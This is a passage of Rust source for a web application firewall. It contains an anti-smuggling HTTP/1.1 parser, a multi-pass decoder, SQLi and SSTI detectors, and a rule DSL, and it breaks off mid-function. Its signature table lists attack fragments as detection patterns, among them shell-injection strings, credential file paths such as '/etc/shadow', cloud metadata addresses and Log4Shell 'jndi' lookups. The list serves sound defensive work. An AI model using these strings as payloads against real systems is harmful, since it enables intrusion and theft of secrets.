//! AVX2-Accelerated Web Application Firewall (WAF) & Strict HTTP/1.1 Parser.
//!
//! Architecture:
//! 1. **Strict RFC 9112 Anti-Smuggling Parser (`parse_http_request`)**:
//!    - Uses `aegis_asm::find_crlf` (AVX2 32B/iter) to scan header boundaries.
//!    - Hard-rejects `CL.TE` / `TE.CL` smuggling, duplicate `Content-Length`,
//!      bare `\r`/`\n` CRLF injection, invalid methods/versions, and >16 KiB headers.
//! 2. **AVX2 Fast-Path Screen + Multi-Pass Canonicalizer**:
//!    - Uses `aegis_asm::waf_first_trigger` + `aegis_asm::ascii_tolower` to bypass
//!      expensive decoding on benign static traffic while still catching triggerless
//!      attacks (`../`, `169.254.169.254`, `union select`).
//!    - Performs up to 3 rounds of URL decoding (catching `%252e%252e`), HTML
//!      entity normalization, and SQL `/*comment*/` stripping.
//! 3. **OWASP-Class Rule Engine**:
//!    - Detects SQLi, XSS, Path Traversal/LFI, Command Injection, SSRF / Cloud
//!      Metadata access, and Log4Shell / SSTI payloads with rule IDs & severity.
//! 4. **Declarative Firewall Rule DSL (`CustomRule`)**:
//!    - Cloudflare-style boolean expressions with IPv4 CIDR matching:
//!      `http.path starts_with "/admin" and not ip.src in 127.0.0.0/8 -> block`.

#![forbid(unsafe_code)]

use std::net::{IpAddr, Ipv4Addr};
use std::sync::atomic::{AtomicU64, Ordering};

use aegis_asm::{ascii_tolower, find_crlf, waf_first_trigger};

pub const MAX_HEADER_BYTES: usize = 16 * 1024;
pub const MAX_HEADERS: usize = 64;
pub const MAX_BODY_BYTES: usize = 2 * 1024 * 1024;

// =========================================================================
// 1. Strict HTTP/1.1 Request Parser (Anti-Smuggling)
// =========================================================================

#[derive(Clone, Debug, PartialEq, Eq)]
pub struct HttpRequest {
    pub method: String,
    pub raw_target: String,
    pub path: String,
    pub query: String,
    pub version: String,
    pub headers: Vec<(String, String)>, // lowercased header names
    pub body: Vec<u8>,
}

impl HttpRequest {
    pub fn header(&self, name: &str) -> Option<&str> {
        let low = name.to_ascii_lowercase();
        self.headers
            .iter()
            .find(|(k, _)| k == &low)
            .map(|(_, v)| v.as_str())
    }

    pub fn host(&self) -> Option<&str> {
        self.header("host")
    }

    pub fn user_agent(&self) -> Option<&str> {
        self.header("user-agent")
    }

    pub fn cookie(&self) -> Option<&str> {
        self.header("cookie")
    }
}

#[derive(Clone, Debug, PartialEq, Eq)]
pub enum ParseError {
    Incomplete,
    HeaderTooLarge,
    TooManyHeaders,
    InvalidRequestLine,
    UnsupportedVersion,
    InvalidHeaderSyntax,
    BareCrOrLf,
    SmugglingClTeConflict,
    DuplicateContentLength,
    InvalidContentLength,
    MissingHostHeader,
    InvalidChunkedEncoding,
    BodyTooLarge,
}

impl std::fmt::Display for ParseError {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        write!(f, "{self:?}")
    }
}

/// Find `\r\n\r\n` header terminator using AVX2 `find_crlf`.
pub fn find_header_end(buf: &[u8]) -> Option<usize> {
    let mut off = 0usize;
    while off + 4 <= buf.len() {
        let rel = find_crlf(&buf[off..])?;
        let pos = off + rel;
        if pos + 3 < buf.len() && buf[pos + 2] == b'\r' && buf[pos + 3] == b'\n' {
            return Some(pos + 4);
        }
        off = pos + 2;
    }
    None
}

fn contains_bare_cr_or_lf(line: &[u8]) -> bool {
    line.iter().any(|&b| b == b'\r' || b == b'\n')
}

fn is_valid_method(m: &[u8]) -> bool {
    !m.is_empty()
        && m.len() <= 16
        && m.iter().all(|&b| b.is_ascii_uppercase())
}

fn decode_chunked(data: &[u8]) -> Result<(Vec<u8>, usize), ParseError> {
    let mut out = Vec::new();
    let mut pos = 0usize;
    loop {
        let rel = find_crlf(&data[pos..]).ok_or(ParseError::Incomplete)?;
        let size_line = &data[pos..pos + rel];
        if contains_bare_cr_or_lf(size_line) {
            return Err(ParseError::BareCrOrLf);
        }
        let size_str = std::str::from_utf8(size_line)
            .map_err(|_| ParseError::InvalidChunkedEncoding)?
            .split(';')
            .next()
            .unwrap_or("")
            .trim();
        let chunk_len = usize::from_str_radix(size_str, 16)
            .map_err(|_| ParseError::InvalidChunkedEncoding)?;
        pos += rel + 2;
        if chunk_len == 0 {
            // Trailing CRLF after 0-chunk
            if pos + 2 > data.len() {
                return Err(ParseError::Incomplete);
            }
            if &data[pos..pos + 2] != b"\r\n" {
                return Err(ParseError::InvalidChunkedEncoding);
            }
            pos += 2;
            return Ok((out, pos));
        }
        if out.len() + chunk_len > MAX_BODY_BYTES {
            return Err(ParseError::BodyTooLarge);
        }
        if pos + chunk_len + 2 > data.len() {
            return Err(ParseError::Incomplete);
        }
        out.extend_from_slice(&data[pos..pos + chunk_len]);
        pos += chunk_len;
        if &data[pos..pos + 2] != b"\r\n" {
            return Err(ParseError::InvalidChunkedEncoding);
        }
        pos += 2;
    }
}

/// Strictly parse an HTTP/1.x request from `buf`, returning `(request, bytes_consumed)`.
pub fn parse_http_request(buf: &[u8]) -> Result<(HttpRequest, usize), ParseError> {
    let Some(header_end) = find_header_end(buf) else {
        if buf.len() > MAX_HEADER_BYTES {
            return Err(ParseError::HeaderTooLarge);
        }
        return Err(ParseError::Incomplete);
    };
    if header_end > MAX_HEADER_BYTES {
        return Err(ParseError::HeaderTooLarge);
    }

    let head = &buf[..header_end - 4];
    let first_crlf = find_crlf(head).unwrap_or(head.len());
    let req_line = &head[..first_crlf];
    if contains_bare_cr_or_lf(req_line) {
        return Err(ParseError::BareCrOrLf);
    }
    let req_str = std::str::from_utf8(req_line).map_err(|_| ParseError::InvalidRequestLine)?;
    let mut parts = req_str.split(' ');
    let method = parts.next().ok_or(ParseError::InvalidRequestLine)?;
    let target = parts.next().ok_or(ParseError::InvalidRequestLine)?;
    let version = parts.next().ok_or(ParseError::InvalidRequestLine)?;
    if parts.next().is_some() || !is_valid_method(method.as_bytes()) || target.is_empty() {
        return Err(ParseError::InvalidRequestLine);
    }
    if version != "HTTP/1.1" && version != "HTTP/1.0" {
        return Err(ParseError::UnsupportedVersion);
    }

    let (path, query) = match target.split_once('?') {
        Some((p, q)) => (p.to_string(), q.to_string()),
        None => (target.to_string(), String::new()),
    };

    let mut headers = Vec::new();
    let mut content_length: Option<usize> = None;
    let mut has_transfer_encoding = false;
    let mut has_host = false;

    let mut off = if first_crlf + 2 <= head.len() {
        first_crlf + 2
    } else {
        head.len()
    };
    while off < head.len() {
        let rel = find_crlf(&head[off..]).unwrap_or(head.len() - off);
        let line = &head[off..off + rel];
        off = (off + rel + 2).min(head.len());
        if line.is_empty() {
            continue;
        }
        if contains_bare_cr_or_lf(line) {
            return Err(ParseError::BareCrOrLf);
        }
        if headers.len() >= MAX_HEADERS {
            return Err(ParseError::TooManyHeaders);
        }
        let colon = line
            .iter()
            .position(|&b| b == b':')
            .ok_or(ParseError::InvalidHeaderSyntax)?;
        if colon == 0 {
            return Err(ParseError::InvalidHeaderSyntax);
        }
        // RFC 9112 prohibits whitespace before colon in header field names
        if line[..colon].iter().any(|&b| b == b' ' || b == b'\t') {
            return Err(ParseError::InvalidHeaderSyntax);
        }
        let mut name_bytes = line[..colon].to_vec();
        ascii_tolower(&mut name_bytes);
        let name = String::from_utf8(name_bytes).map_err(|_| ParseError::InvalidHeaderSyntax)?;
        let val = std::str::from_utf8(&line[colon + 1..])
            .map_err(|_| ParseError::InvalidHeaderSyntax)?
            .trim()
            .to_string();

        if name == "content-length" {
            if content_length.is_some() {
                return Err(ParseError::DuplicateContentLength);
            }
            if !val.bytes().all(|b| b.is_ascii_digit()) || val.is_empty() {
                return Err(ParseError::InvalidContentLength);
            }
            let parsed: usize = val.parse().map_err(|_| ParseError::InvalidContentLength)?;
            if parsed > MAX_BODY_BYTES {
                return Err(ParseError::BodyTooLarge);
            }
            content_length = Some(parsed);
        } else if name == "transfer-encoding" {
            has_transfer_encoding = true;
        } else if name == "host" {
            has_host = true;
        }

        headers.push((name, val));
    }

    // Hard anti-smuggling rule: NEVER accept both Content-Length and Transfer-Encoding
    if content_length.is_some() && has_transfer_encoding {
        return Err(ParseError::SmugglingClTeConflict);
    }
    if version == "HTTP/1.1" && !has_host {
        return Err(ParseError::MissingHostHeader);
    }

    let (body, total_consumed) = if has_transfer_encoding {
        let (decoded, used) = decode_chunked(&buf[header_end..])?;
        (decoded, header_end + used)
    } else if let Some(cl) = content_length {
        if buf.len() < header_end + cl {
            return Err(ParseError::Incomplete);
        }
        (buf[header_end..header_end + cl].to_vec(), header_end + cl)
    } else {
        (Vec::new(), header_end)
    };

    Ok((
        HttpRequest {
            method: method.to_string(),
            raw_target: target.to_string(),
            path,
            query,
            version: version.to_string(),
            headers,
            body,
        },
        total_consumed,
    ))
}

// =========================================================================
// 2. Multi-Pass Canonicalizer + OWASP Rule Scanner
// =========================================================================

fn hex_val(b: u8) -> Option<u8> {
    match b {
        b'0'..=b'9' => Some(b - b'0'),
        b'a'..=b'f' => Some(b - b'a' + 10),
        b'A'..=b'F' => Some(b - b'A' + 10),
        _ => None,
    }
}

fn url_decode_once(input: &[u8]) -> (Vec<u8>, bool) {
    let mut out = Vec::with_capacity(input.len());
    let mut changed = false;
    let mut i = 0usize;
    while i < input.len() {
        if input[i] == b'%' && i + 2 < input.len() {
            if let (Some(h), Some(l)) = (hex_val(input[i + 1]), hex_val(input[i + 2])) {
                out.push((h << 4) | l);
                i += 3;
                changed = true;
                continue;
            }
        } else if input[i] == b'+' {
            out.push(b' ');
            i += 1;
            changed = true;
            continue;
        }
        out.push(input[i]);
        i += 1;
    }
    (out, changed)
}

fn decode_html_entities_once(s: &str) -> (String, bool) {
    if !s.contains('&') {
        return (s.to_string(), false);
    }
    let bytes = s.as_bytes();
    let mut out = String::with_capacity(s.len());
    let mut changed = false;
    let mut i = 0usize;
    while i < bytes.len() {
        if bytes[i] == b'&' {
            let rest = &s[i + 1..];
            // Numeric entity: &#NN; or &#xHH; (semicolon optional in HTML5)
            if let Some(after_hash) = rest.strip_prefix('#') {
                let (is_hex, digits_src, prefix_len) =
                    if let Some(h) = after_hash.strip_prefix('x').or_else(|| after_hash.strip_prefix('X')) {
                        (true, h, 3usize)
                    } else {
                        (false, after_hash, 2usize)
                    };
                let mut dlen = 0usize;
                for b in digits_src.bytes() {
                    let ok = if is_hex {
                        b.is_ascii_hexdigit()
                    } else {
                        b.is_ascii_digit()
                    };
                    if ok && dlen < 8 {
                        dlen += 1;
                    } else {
                        break;
                    }
                }
                if dlen > 0 {
                    let num_str = &digits_src[..dlen];
                    let radix = if is_hex { 16 } else { 10 };
                    if let Ok(code) = u32::from_str_radix(num_str, radix) {
                        if let Some(ch) = char::from_u32(code) {
                            let has_semi = digits_src.as_bytes().get(dlen) == Some(&b';');
                            out.push(ch);
                            i += prefix_len + dlen + usize::from(has_semi);
                            changed = true;
                            continue;
                        }
                    }
                }
            } else {
                // Common named HTML entities (already ASCII-lowercased by caller)
                const NAMED: &[(&str, char)] = &[
                    ("lt;", '<'),
                    ("gt;", '>'),
                    ("quot;", '"'),
                    ("apos;", '\''),
                    ("amp;", '&'),
                    ("sol;", '/'),
                    ("bsol;", '\\'),
                    ("lbrace;", '{'),
                    ("rbrace;", '}'),
                    ("lcub;", '{'),
                    ("rcub;", '}'),
                    ("dollar;", '$'),
                    ("num;", '#'),
                    ("percnt;", '%'),
                    ("colon;", ':'),
                    ("semi;", ';'),
                    ("equals;", '='),
                    ("lpar;", '('),
                    ("rpar;", ')'),
                    ("tab;", ' '),
                    ("newline;", ' '),
                ];
                let mut matched = false;
                for &(ent, ch) in NAMED {
                    if rest.starts_with(ent) {
                        out.push(ch);
                        i += 1 + ent.len();
                        changed = true;
                        matched = true;
                        break;
                    }
                }
                if matched {
                    continue;
                }
            }
        }
        let ch = s[i..].chars().next().unwrap();
        out.push(ch);
        i += ch.len_utf8();
    }
    (out, changed)
}

fn decode_backslash_escapes_once(s: &str) -> (String, bool) {
    if !s.contains('\\') {
        return (s.to_string(), false);
    }
    let bytes = s.as_bytes();
    let mut out = String::with_capacity(s.len());
    let mut changed = false;
    let mut i = 0usize;
    while i < bytes.len() {
        if bytes[i] == b'\\' && i + 1 < bytes.len() {
            let next = bytes[i + 1];
            if (next == b'x' || next == b'X') && i + 3 < bytes.len() {
                if let (Some(h), Some(l)) = (hex_val(bytes[i + 2]), hex_val(bytes[i + 3])) {
                    let v = (h << 4) | l;
                    out.push(v as char);
                    i += 4;
                    changed = true;
                    continue;
                }
            } else if (next == b'u' || next == b'U') && i + 5 < bytes.len() {
                if let (Some(a), Some(b), Some(c), Some(d)) = (
                    hex_val(bytes[i + 2]),
                    hex_val(bytes[i + 3]),
                    hex_val(bytes[i + 4]),
                    hex_val(bytes[i + 5]),
                ) {
                    let code = ((a as u32) << 12) | ((b as u32) << 8) | ((c as u32) << 4) | (d as u32);
                    if let Some(ch) = char::from_u32(code) {
                        out.push(ch);
                        i += 6;
                        changed = true;
                        continue;
                    }
                }
            }
        }
        let ch = s[i..].chars().next().unwrap();
        out.push(ch);
        i += ch.len_utf8();
    }
    (out, changed)
}

fn collapse_spaces(s: &str) -> String {
    let mut collapsed = String::with_capacity(s.len());
    let mut prev_space = false;
    for ch in s.chars() {
        let is_sp = ch == ' '
            || ch == '\t'
            || ch == '\r'
            || ch == '\n'
            || ch == '\x0b'
            || ch == '\x0c'
            || ch == '\u{00a0}';
        if is_sp {
            if !prev_space {
                collapsed.push(' ');
            }
            prev_space = true;
        } else {
            collapsed.push(ch);
            prev_space = false;
        }
    }
    collapsed
}

fn strip_sql_comments(mut s: String, replacement: &str) -> String {
    while let Some(start) = s.find("/*") {
        if let Some(end_rel) = s[start + 2..].find("*/") {
            s.replace_range(start..start + 2 + end_rel + 2, replacement);
        } else {
            break;
        }
    }
    collapse_spaces(&s)
}

/// Fixpoint multi-layer canonicalization (URL decoding + full named/numeric HTML
/// entity decoding + `\xHH`/`\uHHHH` escape decoding up to 10 passes + SQL comment
/// normalization + AVX2 ASCII lowercase).
/// Returns `(comment_elided_form, comment_spaced_form, saw_null, decode_rounds)`.
pub fn canonicalize_for_waf_detailed(raw: &[u8]) -> (String, String, bool, u8) {
    let mut buf = raw.to_vec();
    let mut saw_null = buf.contains(&0);
    let mut decode_rounds: u8 = 0;

    // Decode interleaved URL / HTML-entity / backslash-hex encodings to fixpoint (cap 10 rounds)
    for _ in 0..10 {
        let mut round_changed = false;

        let (url_next, url_ch) = url_decode_once(&buf);
        if url_next.contains(&0) {
            saw_null = true;
        }
        buf = url_next;
        round_changed |= url_ch;

        ascii_tolower(&mut buf);
        let mut text = String::from_utf8_lossy(&buf).into_owned();

        let (ent_next, ent_ch) = decode_html_entities_once(&text);
        if ent_ch {
            if ent_next.as_bytes().contains(&0) {
                saw_null = true;
            }
            text = ent_next;
            round_changed = true;
        }

        let (esc_next, esc_ch) = decode_backslash_escapes_once(&text);
        if esc_ch {
            if esc_next.as_bytes().contains(&0) {
                saw_null = true;
            }
            text = esc_next;
            round_changed = true;
        }

        buf = text.into_bytes();
        if round_changed {
            decode_rounds = decode_rounds.saturating_add(1);
        } else {
            break;
        }
    }

    ascii_tolower(&mut buf);
    let s = String::from_utf8_lossy(&buf).into_owned();
    if s.contains("/*") {
        let elided = strip_sql_comments(s.clone(), "");
        let spaced = strip_sql_comments(s, " ");
        (elided, spaced, saw_null, decode_rounds)
    } else {
        let c = collapse_spaces(&s);
        (c, String::new(), saw_null, decode_rounds)
    }
}

/// Backwards-compatible wrapper returning `(comment_elided_form, comment_spaced_form, saw_null)`.
pub fn canonicalize_for_waf(raw: &[u8]) -> (String, String, bool) {
    let (a, b, saw_null, _) = canonicalize_for_waf_detailed(raw);
    (a, b, saw_null)
}

/// Structural SQLi tautology detector catching `'='1`, `'a'='a'`, `'1'='1'`,
/// `'or'1'='1`, `1' or 2=2`, `or true--`, `admin'--`, `') or (1=1)`, etc.
/// without false-positiving on benign English text or JSON payloads.
fn detect_sqli_tautology(s: &str) -> Option<&'static str> {
    let b = s.as_bytes();
    // 1) Quote-equals tautology: `'='` (e.g. `'='1`, `'a'='a'`, `''=''`) or `'='` with optional spaces
    if s.contains("'='") || s.contains("' = '") || s.contains("''=''") || s.contains("'!='") {
        return Some("quote-equals tautology");
    }
    // 2) Quoted SQL comment termination: `'--`, `' --`, `'#`, `')--`, `')#`
    if s.contains("'--") || s.contains("' --") || s.contains("')--") || s.contains("') --") {
        return Some("quote-comment termination");
    }
    // 3) Quote + OR/AND boolean injection (with or without spaces / parens)
    if s.contains("'or'")
        || s.contains("' or '")
        || s.contains("'or(")
        || s.contains("' or(")
        || s.contains("')or(")
        || s.contains("') or (")
        || s.contains("') or '")
        || s.contains("'||'")
        || s.contains("' or true")
        || s.contains("'or true")
        || s.contains(" or true--")
        || s.contains(" or true ")
    {
        return Some("boolean quote injection");
    }
    // 4) Generic `or <tok>=<tok>` / `or(<tok>=<tok>)` numeric or short-token tautology (e.g., `or 2=2`, `' or 42=42`)
    for (idx, _) in s.match_indices("or") {
        let prev_ok = idx == 0
            || matches!(b[idx - 1], b' ' | b'\'' | b'"' | b')' | b';' | b'(');
        let after = idx + 2;
        if !prev_ok || after >= b.len() {
            continue;
        }
        if !matches!(b[after], b' ' | b'(' | b'\'' | b'"') {
            continue;
        }
        let tail = s[after..].trim_start_matches([' ', '(']);
        if let Some(eq_pos) = tail.find('=') {
            if eq_pos > 0 && eq_pos <= 16 {
                let lhs = tail[..eq_pos].trim().trim_matches(['\'', '"']);
                let rhs_full = tail[eq_pos + 1..].trim_start();
                let rhs_tok: String = rhs_full
                    .chars()
                    .take_while(|c| c.is_ascii_alphanumeric() || *c == '\'' || *c == '"')
                    .collect();
                let rhs = rhs_tok.trim_matches(['\'', '"']);
                if !lhs.is_empty()
                    && lhs == rhs
                    && lhs.bytes().all(|c| c.is_ascii_alphanumeric())
                {
                    return Some("boolean equality tautology");
                }
            }
        }
    }
    None
}

/// Structural EL/SSTI expression detector catching `${7*7}`, `${T(java...)}`,
/// `${ctx.*}`, `#{7*7}`, `*{7*7}` while avoiding false positives on harmless currency (`$50`).
fn detect_el_ssti(s: &str) -> Option<&'static str> {
    let mut start = 0usize;
    while let Some(rel) = s[start..].find("${") {
        let open = start + rel + 2;
        if let Some(close_rel) = s[open..].find('}') {
            let expr = s[open..open + close_rel].trim();
            if !expr.is_empty() && expr.len() <= 256 {
                let has_math_or_call = expr.contains('*')
                    || expr.contains('/')
                    || expr.contains('+')
                    || expr.contains('(')
                    || expr.contains("t(")
                    || expr.contains(':')
                    || expr.contains("runtime")
                    || expr.contains("class")
                    || expr.contains("env")
                    || expr.contains("sys")
                    || expr.contains("self.")
                    || expr.contains("config");
                if has_math_or_call {
                    return Some("EL/SSTI ${...} expression");
                }
            }
            start = open + close_rel + 1;
        } else {
            break;
        }
    }
    None
}

#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum WafCategory {
    SqlInjection,
    CrossSiteScripting,
    PathTraversal,
    CommandInjection,
    Ssrf,
    Log4ShellSsti,
    ProtocolSmuggling,
    CustomRule,
}

#[derive(Clone, Debug, PartialEq, Eq)]
pub struct WafMatch {
    pub rule_id: String,
    pub category: WafCategory,
    pub score: u32,
    pub detail: String,
}

#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum WafMode {
    Enforce,
    Monitor,
    Paranoid,
}

#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum WafAction {
    Allow,
    LogOnly,
    Challenge,
    Block,
}

#[derive(Clone, Debug)]
pub struct WafVerdict {
    pub action: WafAction,
    pub total_score: u32,
    pub fast_path_bypassed: bool,
    pub matches: Vec<WafMatch>,
}

struct SignatureRule {
    id: &'static str,
    category: WafCategory,
    score: u32,
    pattern: &'static str,
}

const OWASP_RULES: &[SignatureRule] = &[
    // SQL Injection
    SignatureRule { id: "AEGIS-SQLI-001", category: WafCategory::SqlInjection, score: 60, pattern: "union select" },
    SignatureRule { id: "AEGIS-SQLI-002", category: WafCategory::SqlInjection, score: 60, pattern: "union all select" },
    SignatureRule { id: "AEGIS-SQLI-003", category: WafCategory::SqlInjection, score: 55, pattern: "' or '1'='1" },
    SignatureRule { id: "AEGIS-SQLI-004", category: WafCategory::SqlInjection, score: 55, pattern: "' or 1=1" },
    SignatureRule { id: "AEGIS-SQLI-005", category: WafCategory::SqlInjection, score: 50, pattern: " or 1=1" },
    SignatureRule { id: "AEGIS-SQLI-006", category: WafCategory::SqlInjection, score: 60, pattern: "drop table" },
    SignatureRule { id: "AEGIS-SQLI-007", category: WafCategory::SqlInjection, score: 50, pattern: "information_schema" },
    SignatureRule { id: "AEGIS-SQLI-008", category: WafCategory::SqlInjection, score: 50, pattern: "sleep(" },
    SignatureRule { id: "AEGIS-SQLI-009", category: WafCategory::SqlInjection, score: 50, pattern: "benchmark(" },
    SignatureRule { id: "AEGIS-SQLI-010", category: WafCategory::SqlInjection, score: 55, pattern: "waitfor delay" },
    SignatureRule { id: "AEGIS-SQLI-011", category: WafCategory::SqlInjection, score: 60, pattern: "xp_cmdshell" },
    SignatureRule { id: "AEGIS-SQLI-012", category: WafCategory::SqlInjection, score: 55, pattern: "';--" },
    SignatureRule { id: "AEGIS-SQLI-013", category: WafCategory::SqlInjection, score: 55, pattern: "pg_sleep(" },
    SignatureRule { id: "AEGIS-SQLI-014", category: WafCategory::SqlInjection, score: 55, pattern: "extractvalue(" },
    SignatureRule { id: "AEGIS-SQLI-015", category: WafCategory::SqlInjection, score: 55, pattern: "updatexml(" },
    SignatureRule { id: "AEGIS-SQLI-016", category: WafCategory::SqlInjection, score: 60, pattern: "into outfile" },
    SignatureRule { id: "AEGIS-SQLI-017", category: WafCategory::SqlInjection, score: 60, pattern: "load_file(" },
    SignatureRule { id: "AEGIS-SQLI-018", category: WafCategory::SqlInjection, score: 55, pattern: "union(select" },
    // Cross-Site Scripting (XSS)
    SignatureRule { id: "AEGIS-XSS-001", category: WafCategory::CrossSiteScripting, score: 65, pattern: "<script" },
    SignatureRule { id: "AEGIS-XSS-002", category: WafCategory::CrossSiteScripting, score: 60, pattern: "javascript:" },
    SignatureRule { id: "AEGIS-XSS-003", category: WafCategory::CrossSiteScripting, score: 55, pattern: "onerror=" },
    SignatureRule { id: "AEGIS-XSS-004", category: WafCategory::CrossSiteScripting, score: 55, pattern: "onload=" },
    SignatureRule { id: "AEGIS-XSS-005", category: WafCategory::CrossSiteScripting, score: 55, pattern: "onmouseover=" },
    SignatureRule { id: "AEGIS-XSS-006", category: WafCategory::CrossSiteScripting, score: 60, pattern: "<iframe" },
    SignatureRule { id: "AEGIS-XSS-007", category: WafCategory::CrossSiteScripting, score: 55, pattern: "<svg" },
    SignatureRule { id: "AEGIS-XSS-008", category: WafCategory::CrossSiteScripting, score: 55, pattern: "document.cookie" },
    SignatureRule { id: "AEGIS-XSS-009", category: WafCategory::CrossSiteScripting, score: 50, pattern: "alert(" },
    // Path Traversal & LFI
    SignatureRule { id: "AEGIS-LFI-001", category: WafCategory::PathTraversal, score: 65, pattern: "../" },
    SignatureRule { id: "AEGIS-LFI-002", category: WafCategory::PathTraversal, score: 65, pattern: "..\\" },
    SignatureRule { id: "AEGIS-LFI-003", category: WafCategory::PathTraversal, score: 70, pattern: "/etc/passwd" },
    SignatureRule { id: "AEGIS-LFI-004", category: WafCategory::PathTraversal, score: 70, pattern: "/etc/shadow" },
    SignatureRule { id: "AEGIS-LFI-005", category: WafCategory::PathTraversal, score: 65, pattern: "/proc/self/environ" },
    SignatureRule { id: "AEGIS-LFI-006", category: WafCategory::PathTraversal, score: 65, pattern: "windows/win.ini" },
    // Command Injection
    SignatureRule { id: "AEGIS-CMDI-001", category: WafCategory::CommandInjection, score: 65, pattern: "; cat " },
    SignatureRule { id: "AEGIS-CMDI-002", category: WafCategory::CommandInjection, score: 65, pattern: "| sh" },
    SignatureRule { id: "AEGIS-CMDI-003", category: WafCategory::CommandInjection, score: 65, pattern: "/bin/sh" },
    SignatureRule { id: "AEGIS-CMDI-004", category: WafCategory::CommandInjection, score: 65, pattern: "/bin/bash" },
    SignatureRule { id: "AEGIS-CMDI-005", category: WafCategory::CommandInjection, score: 60, pattern: "$(" },
    SignatureRule { id: "AEGIS-CMDI-006", category: WafCategory::CommandInjection, score: 65, pattern: "&& whoami" },
    SignatureRule { id: "AEGIS-CMDI-007", category: WafCategory::CommandInjection, score: 65, pattern: "cmd.exe" },
    SignatureRule { id: "AEGIS-CMDI-008", category: WafCategory::CommandInjection, score: 65, pattern: "; id" },
    // SSRF & Cloud Metadata
    SignatureRule { id: "AEGIS-SSRF-001", category: WafCategory::Ssrf, score: 75, pattern: "169.254.169.254" },
    SignatureRule { id: "AEGIS-SSRF-002", category: WafCategory::Ssrf, score: 75, pattern: "metadata.google.internal" },
    SignatureRule { id: "AEGIS-SSRF-003", category: WafCategory::Ssrf, score: 75, pattern: "100.100.100.200" },
    SignatureRule { id: "AEGIS-SSRF-004", category: WafCategory::Ssrf, score: 65, pattern: "file://" },
    SignatureRule { id: "AEGIS-SSRF-005", category: WafCategory::Ssrf, score: 65, pattern: "gopher://" },
    SignatureRule { id: "AEGIS-SSRF-006", category: WafCategory::Ssrf, score: 65, pattern: "dict://" },
    // Log4Shell & SSTI
    SignatureRule { id: "AEGIS-JNDI-001", category: WafCategory::Log4ShellSsti, score: 85, pattern: "${jndi:" },
    SignatureRule { id: "AEGIS-JNDI-002", category: WafCategory::Log4ShellSsti, score: 70, pattern: "${env:" },
    SignatureRule { id: "AEGIS-JNDI-003", category: WafCategory::Log4ShellSsti, score: 70, pattern: "${lower:" },
    SignatureRule { id: "AEGIS-SSTI-001", category: WafCategory::Log4ShellSsti, score: 60, pattern: "{{" },
    SignatureRule { id: "AEGIS-SSTI-002", category: WafCategory::Log4ShellSsti, score: 55, pattern: "{%" },
    SignatureRule { id: "AEGIS-SSTI-003", category: WafCategory::Log4ShellSsti, score: 60, pattern: "#{" },
    SignatureRule { id: "AEGIS-SSTI-004", category: WafCategory::Log4ShellSsti, score: 60, pattern: "<%=" },
    SignatureRule { id: "AEGIS-SSTI-005", category: WafCategory::Log4ShellSsti, score: 55, pattern: "*{" },
    SignatureRule { id: "AEGIS-SSTI-006", category: WafCategory::Log4ShellSsti, score: 70, pattern: "__class__" },
    SignatureRule { id: "AEGIS-SSTI-007", category: WafCategory::Log4ShellSsti, score: 70, pattern: "__subclasses__" },
    SignatureRule { id: "AEGIS-SSTI-008", category: WafCategory::Log4ShellSsti, score: 70, pattern: "__globals__" },
    SignatureRule { id: "AEGIS-SSTI-009", category: WafCategory::Log4ShellSsti, score: 70, pattern: "__builtins__" },
];

// =========================================================================
// 3. Declarative Custom Firewall Rule DSL
// =========================================================================

#[derive(Clone, Debug)]
pub struct Ipv4Cidr {
    pub network: u32,
    pub mask: u32,
}

impl Ipv4Cidr {
    pub fn parse(s: &str) -> Result<Self, String> {
        let (ip_s, prefix_s) = s
            .split_once('/')
            .ok_or_else(|| format!("invalid CIDR '{s}'"))?;
        let ip: Ipv4Addr = ip_s.parse().map_err(|_| format!("invalid IPv4 '{ip_s}'"))?;
        let bits: u32 = prefix_s
            .parse()
            .map_err(|_| format!("invalid prefix '{prefix_s}'"))?;
        if bits > 32 {
            return Err("CIDR prefix > 32".into());
        }
        let mask = if bits == 0 { 0 } else { !0u32 << (32 - bits) };
        Ok(Self {
            network: u32::from(ip) & mask,
            mask,
        })
    }

    pub fn contains(&self, ip: IpAddr) -> bool {
        match ip {
            IpAddr::V4(v4) => (u32::from(v4) & self.mask) == self.network,
            IpAddr::V6(_) => false,
        }
    }
}

#[derive(Clone, Debug)]
pub enum ClauseOp {
    Eq(String),
    Neq(String),
    Contains(String),
    StartsWith(String),
    InCidr(Ipv4Cidr),
}

#[derive(Clone, Debug)]
pub struct Clause {
    pub negated: bool,
    pub field: String,
    pub op: ClauseOp,
}

#[derive(Clone, Debug)]
pub struct CustomRule {
    pub id: String,
    pub clauses: Vec<Clause>, // AND-ed together
    pub action: WafAction,
}

impl CustomRule {
    /// Parse a rule such as:
    /// `http.path starts_with "/admin" and not ip.src in 127.0.0.0/8 -> block`
    pub fn parse(id: &str, expr: &str) -> Result<Self, String> {
        let (cond_part, act_part) = expr
            .split_once("->")
            .ok_or_else(|| "missing '-> <action>'".to_string())?;
        let action = match act_part.trim().to_ascii_lowercase().as_str() {
            "block" => WafAction::Block,
            "challenge" => WafAction::Challenge,
            "allow" => WafAction::Allow,
            "log" => WafAction::LogOnly,
            other => return Err(format!("unknown action '{other}'")),
        };

        let mut clauses = Vec::new();
        for raw_clause in cond_part.split(" and ") {
            let mut s = raw_clause.trim();
            if s.is_empty() {
                continue;
            }
            let negated = if let Some(rest) = s.strip_prefix("not ") {
                s = rest.trim();
                true
            } else {
                false
            };
            let mut tokens = s.splitn(3, ' ');
            let field = tokens
                .next()
                .ok_or_else(|| "missing field".to_string())?
                .trim()
                .to_string();
            let op_str = tokens
                .next()
                .ok_or_else(|| "missing operator".to_string())?
                .trim();
            let raw_val = tokens
                .next()
                .ok_or_else(|| "missing operand".to_string())?
                .trim()
                .trim_matches('"')
                .to_string();

            let op = match op_str {
                "==" => ClauseOp::Eq(raw_val),
                "!=" => ClauseOp::Neq(raw_val),
                "contains" => ClauseOp::Contains(raw_val),
                "starts_with" => ClauseOp::StartsWith(raw_val),
                "in" => ClauseOp::InCidr(Ipv4Cidr::parse(&raw_val)?),
                other => return Err(format!("unknown operator '{other}'")),
            };
            clauses.push(Clause { negated, field, op });
        }
        if clauses.is_empty() {
            return Err("rule must contain at least one clause".into());
        }
        Ok(Self {
            id: id.to_string(),
            clauses,
            action,
        })
    }

    pub fn matches(&self, req: &HttpRequest, client_ip: IpAddr) -> bool {
        for c in &self.clauses {
            let hit = match &c.op {
